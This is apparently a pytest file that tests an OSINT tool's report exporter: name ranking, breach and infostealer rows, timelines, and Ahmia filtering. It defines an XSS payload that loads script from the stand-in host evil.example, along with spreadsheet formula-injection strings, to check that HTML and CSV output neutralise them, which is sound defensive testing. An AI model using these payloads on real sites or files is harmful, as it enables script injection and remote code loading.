"""Report quality: believable names, honest grades, breach details, safe files."""

import csv
import io

import pytest
from factories import exporter, exposure
from modules.crossref.crossref_tasks import best_name, correlate, doubtful_name

MAIL = "jd@example.com"
PAYLOAD = "\"><svg/onload=import('//evil.example/x')>"


def _res(module, param, raw=None, profile=None, timeline=None):
    return [
        {"module": module},
        {"param": param},
        {"validation": "soft"},
        {"raw": raw if raw is not None else {"ok": 1}},
        {"graphic": []},
        {"profile": profile or []},
        {"timeline": timeline or []},
    ]


def _signup(module, *sites):
    social = [{"name": s, "username": MAIL, "url": "Not Determined"} for s in sites]
    return _res(module, MAIL, profile=[{"social": social}])


def _collected():
    breach = {
        "breach": "Acme",
        "xposed_date": "2021",
        "xposed_records": 1200,
        "xposed_data": "Names;Passwords",
        "industry": "Retail",
    }
    stealer = {
        "date_compromised": "2024-05-01T10:00:00.000Z",
        "computer_name": "Not Found",
        "operating_system": "Windows 11",
        "ip": "****",
        "total_user_services": 3,
        "total_corporate_services": 1,
    }
    return {
        ("holehe", MAIL): _signup("holehe", "Adobe", "Canva"),
        ("userscanner", MAIL): _signup("userscanner", "Adobe"),
        ("emailreg", MAIL): _signup("emailreg", "Adobe", "Canva"),
        ("github", "jd"): _res(
            "github",
            "jd",
            profile=[{"name": PAYLOAD}, {"bio": "=HYPERLINK(1)"}],
            timeline=[{"date": "2020/01/02 03:04:05", "action": "created"}],
        ),
        ("maigret", "jd"): _res("maigret", "jd", profile=[{"name": PAYLOAD}]),
        ("pgp", MAIL): _res(
            "pgp",
            MAIL,
            profile=[{"name": "john doe"}, {"name": "John Doe"}, {"name": "JohnDoe"}],
            timeline=[
                {"date": f"2015-01-{d:02}", "action": "key created"}
                for d in range(1, 9)
            ],
        ),
        ("leaks", MAIL): _res(
            "leaks",
            MAIL,
            raw={"ExposedBreaches": {"breaches_details": [breach]}},
            timeline=[{"date": "2021", "action": "Leak : Acme"}],
        ),
        ("hudsonrock", MAIL): _res(
            "hudsonrock",
            MAIL,
            raw={"queries": [{"value": MAIL, "response": {"stealers": [stealer]}}]},
        ),
    }


@pytest.fixture
def case(monkeypatch):
    monkeypatch.setenv("OSINTTOYS_GEOCODE", "0")
    return exporter.build_case(MAIL, _collected())


@pytest.mark.parametrize(
    "value", [PAYLOAD, "1", "hady1", "https://x.com/a", "@jd", "a_b", "J"]
)
def test_not_a_name(value):
    assert doubtful_name(value)


@pytest.mark.parametrize(
    "value", ["Jean-Luc O'Neil", "Zo\u00eb", "J. Smith", "\u674e\u5c0f\u9f99"]
)
def test_a_name(value):
    assert not doubtful_name(value)


def test_payload_never_becomes_the_subject(case):
    report = case["report"]
    best = best_name(report)
    assert best["value"] == "John Doe" and best["seen"] == 3
    names = [r["value"] for r in report["identity"]["name"]]
    assert names == ["John Doe", PAYLOAD]  # kept as evidence, ranked last


def test_emailreg_is_not_a_source_of_its_own():
    rows = {a["platform"]: a for a in correlate(MAIL, _collected())["accounts"]}
    assert rows["Adobe"]["sources"] == ["holehe", "userscanner"]
    assert rows["Adobe"]["confidence"] == "confirmed"
    assert rows["Canva"]["score"] == 1 and rows["Canva"]["confidence"] == "likely"
    assert rows["Canva"]["kind"] == "registration"
    assert rows["Canva"]["urls"] == []  # "Not Determined" is not a link


def test_breach_and_stealer_rows(case):
    rep = case["report"]
    assert rep["breaches"][0]["data"] == ["Names", "Passwords"]
    assert rep["exposure_summary"]["with_passwords"] == 1
    pc = rep["stealers"][0]
    assert (pc["date"], pc["computer"], pc["ip"], pc["services"]) == (
        "2024-05-01",
        "",
        "",
        4,
    )
    assert exposure.breaches({("leaks", MAIL): _res("leaks", MAIL, raw=[])}) == []


def test_report_of_an_older_crossref_gets_breaches():
    old = correlate(MAIL, _collected())
    for key in ("breaches", "stealers", "exposure_summary", "recovery"):
        del old[key]
    for acc in old["accounts"]:
        del acc["kind"]
    case = exporter.build_case(MAIL, _collected(), old)
    assert case["report"]["breaches"]
    for fmt in exporter.FORMATS:
        assert exporter.render(case, fmt)


def test_timeline_dates_and_grouping(case):
    events = exporter._events(case)
    assert not any("Leak" in e["action"] for e in events)
    assert "2020-01-02 03:04" in [e["date"] for e in events]
    keys = [e for e in events if e["action"] == "key created"]
    assert len(keys) == 1 and keys[0]["detail"].startswith("8 times")


def test_html_is_escaped_and_complete(case):
    text = exporter.to_html(case).decode()
    assert "<svg/onload" not in text
    assert "Acme" in text and "1,200" in text and "OSINT Community" in text
    assert "Not Determined" not in text


def test_csv_is_safe_for_spreadsheets(case):
    body = exporter.to_csv(case)
    assert body.startswith(b"\xef\xbb\xbf")
    rows = list(csv.reader(io.StringIO(body.decode("utf-8-sig"))))
    assert {len(r) for r in rows} == {9}
    assert ["bio", "'=HYPERLINK(1)"] in [r[:2] for r in rows]
    assert any(r[0] == "breach" and r[2] == "Acme" for r in rows)
    assert exporter._cell("+905321234567") == "+905321234567"
    assert exporter._cell("+cmd|x").startswith("'")


def test_empty_case_renders():
    case = exporter.build_case("nobody", {})
    for fmt in exporter.FORMATS:
        assert exporter.render(case, fmt)


def test_ahmia_keeps_only_pages_naming_the_selector():
    from modules.ahmia.ahmia_tasks import mentions

    hit = {"title": "Market", "url": "http://a.onion", "description": ""}
    assert not mentions("johndoe", hit)
    assert mentions("johndoe", {**hit, "description": "seller JohnDoe, escrow"})
    assert not mentions("john", {**hit, "description": "johnson"})
